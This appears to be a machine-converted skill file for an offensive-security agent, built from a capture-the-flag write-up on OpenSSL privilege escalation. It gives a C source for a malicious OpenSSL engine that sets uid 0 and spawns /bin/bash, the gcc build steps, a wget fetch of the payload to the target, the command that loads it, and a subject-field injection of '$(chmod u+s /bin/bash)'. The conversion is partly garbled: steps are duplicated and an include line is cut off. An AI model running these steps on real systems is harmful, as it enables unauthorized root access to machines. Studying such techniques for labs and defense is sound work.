---
id: challenge-openssl-privilege-escalation-a85a0c
name: openssl privilege escalation
description: Reference: https://chaudhary1337.github.io/p/how-to-openssl-cap_setuid-ep-privesc-exploit/
category: pwn
triggers: [openssl privilege escalation, general, unknown, openssl, privilege, escalation]
tools: [wget, file, openssl]
artifacts: [.so, .key]
requires: [target]
auto: false
trusted: false
priority: 30
network: true
validation: imported
source_playbook: jesusgavancho-exploit-notes-599cbf1b2956
source_type: challenge
version: 1.0.0
level: technique
depends_on: [pwn-category-overview]
references: [skill:pwn-category-overview]
created_at: 2026-12-20
updated_at: 2026-12-20
evaluation_status: unverified
---
# openssl privilege escalation

> Converted from a challenge write-up. **Reference only:** this is
> challenge-specific evidence, not a reusable technique. Keep
> `auto: false` and `trusted: false` unless a generic technique is
> extracted and separately tested.

**Source:** `jesusgavancho-exploit-notes-599cbf1b2956.json` (`TECH-6E78C79E375CB7D9`)
**Source validation:** `imported`

## When to use

- openssl privilege escalation
- general
- Unknown

## Steps

### 1. 1. Get Capabilities

Chack capabilities in the target machine. If you see the openssl has the capability set as below, you can successfully exploit it.

```bash
# -r: recursive
getcap -r / 2>/dev/null
```

### 2. 1. Get Capabilities (command 2)

Chack capabilities in the target machine. If you see the openssl has the capability set as below, you can successfully exploit it.

```bash
/usr/bin/openssl = cap_setuid+ep
```

### 3. 2. Create the Exploit in C

In local machine, you need to have “libssl-dev” to use the header file named “openssl/engine.h” in the exploit. If you don't have it yet, install it. Then create "exploit.c". Now compile it using gcc.

```bash
sudo apt install libssl-dev
```

### 4. 2. Create the Exploit in C (command 2)

In local machine, you need to have “libssl-dev” to use the header file named “openssl/engine.h” in the exploit. If you don't have it yet, install it. Then create "exploit.c". Now compile it using gcc.

```bash
#include 

static int bind(ENGINE *e, const char *id) {
    setuid(0); setgid(0);
    system("/bin/bash");
}

IMPLEMENT_DYNAMIC_BIND_FN(bind)
IMPLEMENT_DYNAMIC_CHECK_FN()
```

### 5. 2. Create the Exploit in C (command 3)

In local machine, you need to have “libssl-dev” to use the header file named “openssl/engine.h” in the exploit. If you don't have it yet, install it. Then create "exploit.c". Now compile it using gcc.

```bash
# -fPIC: for generating a shared object (PIC: Position Independent Code)
# -c: compile and assemble, but do not link.
gcc -fPIC -o exploit.o -c exploit.c
# -shared: create a shared library.
gcc -shared -o exploit.so -lcrypto exploit.o
```

### 6. 3. Get the Root Shell

Transfer the "exploit.so" to the target machine. Run the exploit and finally you should get the root shell.

```bash
wget http://:8000/exploit.so
```

### 7. 3. Get the Root Shell (command 2)

Transfer the "exploit.so" to the target machine. Run the exploit and finally you should get the root shell.

```bash
# req: PKCS#10 X.509 Certificate Signing Request (CSR) Management.
# engine: Engine (loadable module) information and manipulation.
openssl req -engine ./exploit.so
```

### 8. Command Injection in Subject

If the above command is executed by root and use values of subjects in any way, we might be able to execute arbitrary command as root.

```bash
openssl x509 -in /opt/example.crt -noout -subject
```

### 9. Exploitation

For example, create a certificate that contains the malicious subject value. When the prompt asks us to enter values, we can insert arbitrary command. Then some shell script, that uses the subject values, is executed as root, our command ($(chmod u+s /bin/bash)) may be executed as root.

```bash
openssl req -x509 -sha256 -nodes -newkey rsa:4096 -keyout /opt/example.key -out /opt/example.crt -days 1

...
Common Name (e.g. server FQDN or YOUR name) []:$(chmod u+s /bin/bash)
...
```

## Placeholders to review

`ENGINE`, `IMPLEMENT_DYNAMIC_BIND_FN`, `IMPLEMENT_DYNAMIC_CHECK_FN`, `PIC`, `PKCS`, `CSR`, `FQDN`, `YOUR`

## Review checklist

- Replace challenge-specific paths, hostnames, hashes, and constants.
- Confirm the command works on a synthetic fixture.
- Set `auto: true` and `trusted: true` only after a successful test.
- Do not store live flags or credentials in this skill.
